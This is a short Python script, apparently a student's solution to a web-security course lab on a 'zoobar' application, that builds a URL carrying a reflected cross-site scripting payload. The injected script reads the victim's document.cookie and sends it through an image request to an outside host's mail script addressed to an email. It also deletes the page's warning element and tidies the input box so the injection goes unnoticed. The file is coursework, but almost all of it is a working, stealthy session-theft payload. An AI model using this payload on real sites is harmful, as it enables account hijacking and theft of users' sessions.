# -*- coding: utf-8 -*-
import sys
try:
    from urllib.parse import quote
except ImportError:
    from urllib import quote

email = "26b903092@stu.hit.edu.cn"

payload = '''"><script>
var mail = 'http://8.160.114.198/6.858/2014/labs/sendmail.php?to=''' + email + '''&payload='
  + encodeURIComponent(document.cookie)
  + '&random=' + Math.random();
(new Image()).src = mail;

window.addEventListener('load', function () {
  var w = document.querySelector('.warning');
  if (w && w.parentNode) w.parentNode.removeChild(w);

  var i = document.querySelector('input[name="user"]');
  if (i) {
    i.value = '';
    i.setAttribute('size', '10');
    i.blur();
  }

  var tw = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT, null, false);
  var n;
  while ((n = tw.nextNode())) {
    if (n.nodeValue.indexOf('size=10>') >= 0) {
      n.nodeValue = n.nodeValue.replace(/" size=10>/g, '');
    }
  }
});
</script>'''

url = "http://localhost:8080/zoobar/index.cgi/users?user=" + quote(payload, safe='')
with open("answer-1.txt", "w") as f:
    f.write(url + "\n")
print("written answer-1.txt")
print(url[:200])